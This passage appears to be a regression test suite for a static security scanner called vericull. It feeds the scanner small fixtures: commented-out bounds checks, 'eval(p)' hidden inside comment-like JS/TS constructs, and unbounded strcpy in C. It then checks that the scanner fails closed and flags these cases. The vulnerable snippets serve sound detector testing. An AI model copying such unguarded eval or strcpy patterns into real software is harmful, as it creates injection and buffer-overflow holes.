    # R10 (independent review R8): H1 hashbang positive claim, M1 uncertain_positive_ranges on break & tainted //, M2 lang="tsx"/ts override, M3 .mts/.cts dir scan, L1 engine name
    r10_hb_pos = SEM.analyze_semantic(
        '\\ufeff#!/usr/bin/env node if (len > MAX) return;\\ncopy(len);\\n',
        [{"needle": "if (len > MAX) return;", "must_be_absent": 0}],
        file_path="hb_guard.js",
    )
    res["r10_h1_bom_hashbang_positive_refused"] = (r10_hb_pos["all_claims_satisfied"] is False)
    r10_m1_js = SEM.analyze_semantic(
        'function f(a, b, len) {\\n  if (a < b) { g(); }\\n  // if (len > MAX) return;\\n  copy(len);\\n}\\n',
        [{"needle": "if (len > MAX) return;", "must_be_absent": 0}],
        file_path="guard.js",
    )
    res["r10_m1_js_lt_positive_refused"] = (
        r10_m1_js["all_claims_satisfied"] is False
        and r10_m1_js["claim_results"][0]["matched_by"] == "incomplete_preprocessing_refused"
        and any(d.get("code") == "JS_TS_CONSERVATIVE_UNMASKED_RANGE" for d in r10_m1_js["diagnostics"])
    )
    r10_m1_ts_bc = SEM.analyze_semantic(
        'const r = a / b; /* x */\\n// if (len > MAX) return;\\ncopy(len);\\n',
        [{"needle": "if (len > MAX) return;", "must_be_absent": 0}],
        file_path="guard.ts",
    )
    res["r10_m1_ts_div_block_positive_refused"] = (
        r10_m1_ts_bc["all_claims_satisfied"] is False
        and r10_m1_ts_bc["claim_results"][0]["matched_by"] == "incomplete_preprocessing_refused"
    )
    r10_m1_ts_sl = SEM.analyze_semantic(
        'const r = a / b; // if (len > MAX) return;\\ncopy(len);\\n',
        [{"needle": "if (len > MAX) return;", "must_be_absent": 0}],
        file_path="guard_sl.ts",
    )
    res["r10_m1_ts_div_same_line_positive_refused"] = (
        r10_m1_ts_sl["all_claims_satisfied"] is False
        and r10_m1_ts_sl["claim_results"][0]["matched_by"] == "incomplete_preprocessing_refused"
    )
    r10_m1_ts_bang = SEM.analyze_semantic(
        'const y = x! / 2; // if (len > MAX) return;\\ncopy(len);\\n',
        [{"needle": "if (len > MAX) return;", "must_be_absent": 0}],
        file_path="guard_bang.ts",
    )
    res["r10_m1_ts_nonnull_bang_positive_refused"] = (
        r10_m1_ts_bang["all_claims_satisfied"] is False
        and r10_m1_ts_bang["claim_results"][0]["matched_by"] == "incomplete_preprocessing_refused"
    )
    r10_m2_tsx = SEM.analyze_semantic(
        'export function C(p: string){ return <div>\\n/*\\n{eval(p)}\\n*/\\n</div>; }\\n',
        [{"needle": "eval(p)", "must_be_absent": 1}],
        lang="tsx",
    )
    res["r10_m2_tsx_no_filepath_fails_closed"] = (r10_m2_tsx["all_claims_satisfied"] is False)
    fp_m2_js = td3 / "jsx_override.js"
    fp_m2_js.write_text('export function C(p){ return <div>\\n/*\\n{eval(p)}\\n*/\\n</div>; }\\n', encoding="utf-8")
    res["r10_m2_js_lang_ts_override_jsx"] = any(
        f["rule_id"] == "VC-JS-001" for f in SEM.scan_file_semantic(fp_m2_js, explicit_lang="ts")["findings"]
    )
    td_mts = td3 / "mts_dir"
    td_mts.mkdir()
    (td_mts / "clean.js").write_text("const ok = 1;\\n", encoding="utf-8")
    (td_mts / "a.mts").write_text('const x = \\x60/*\\x60; eval(p); const y = \\x60*/\\x60;\\n', encoding="utf-8")
    (td_mts / "b.cts").write_text('const x = \\x60/*\\x60; eval(p); const y = \\x60*/\\x60;\\n', encoding="utf-8")
    p_mts = subprocess.run([sys.executable, "-B", "-m", "vericull", "scan", str(td_mts), "--json"], capture_output=True, text=True)
    mts_j = json.loads(p_mts.stdout)
    res["r10_m3_mts_cts_dir_scan"] = (mts_j["files_scanned"] == 3 and mts_j["total_findings"] == 2)
    res["r10_l1_engine_name"] = (r10_m2_tsx["engine"] == "ecmascript_fail_closed_comment_masker")
    r11_m1_ts = SEM.analyze_semantic(
        'x = a / b // note,\\n/ c // if (len > MAX) return;\\ncopy(len);\\n',
        [{"needle": "if (len > MAX) return;", "must_be_absent": 0}],
        file_path="r11_m1.ts",
    )
    res["r11_m1_tainted_comment_prev_sig_positive_refused"] = (
        r11_m1_ts["all_claims_satisfied"] is False
        and r11_m1_ts["claim_results"][0]["matched_by"] == "incomplete_preprocessing_refused"
        and any(d.get("code") == "JS_TS_CONSERVATIVE_UNMASKED_RANGE" for d in r11_m1_ts["diagnostics"])
    )
    for _ext in ("js", "ts", "tsx"):
        r12_m1 = SEM.analyze_semantic(
            'function f(s, len) {\\n  return /a//* x\\n  if (len > MAX) return; */.test(s) && copy(len);\\n}\\n',
            [{"needle": "if (len > MAX) return;", "must_be_absent": 0}],
            file_path=f"r12_m1.{_ext}",
        )
        res[f"r12_m1_regex_block_comment_positive_refused_{_ext}"] = (
            r12_m1["all_claims_satisfied"] is False
            and r12_m1["claim_results"][0]["matched_by"] == "incomplete_preprocessing_refused"
            and any(d.get("code") == "JS_TS_CONSERVATIVE_UNMASKED_RANGE" for d in r12_m1["diagnostics"])
        )

    # R3-M1: C #ifdef __CFG_X, line-spliced #ifdef \\ HAVE_X, and #elifdef mark incomplete_preprocessing=True
    for tag, code_c in (
        ("r3_m1_dunder_cfg", '#include "cfg.h"\\n#ifdef __CFG_X\\nvoid f(char *a, char *b){ strcpy(a, b); }\\n#endif\\n'),
        ("r3_m1_spliced_ifdef", '#include "cfg.h"\\n#ifdef \\\\\\nHAVE_X\\nvoid f(char *a, char *b){ strcpy(a, b); }\\n#endif\\n'),
        ("r3_m1_elifdef", '#include "cfg.h"\\n#if 0\\nint a;\\n#elifdef HAVE_X\\nvoid f(char *a, char *b){ strcpy(a, b); }\\n#endif\\n'),
    ):
        fp_c = td3 / f"{tag}.c"
        fp_c.write_text(code_c, encoding="utf-8")
        sc_c = SEM.scan_file_semantic(fp_c)
        res[tag] = sc_c["incomplete_preprocessing"] is True

# R3-L1: Mach probe exception path fails closed (emits MACH_PROBE_ERR + sys.exit(12) rather than false MACH_DENIED)
ew_src = Path("vericull/exec_witness.py").read_text(encoding="utf-8")
res["r3_l1_mach_probe_fail_closed"] = ("MACH_PROBE_ERR:" in ew_src) and ("sys.exit(12)" in ew_src)

print(json.dumps(res))
`));
  for (const [k, v] of Object.entries(out)) {
    assert.equal(v, true, `SEC-P18 regression failed: ${k}`);
  }
});
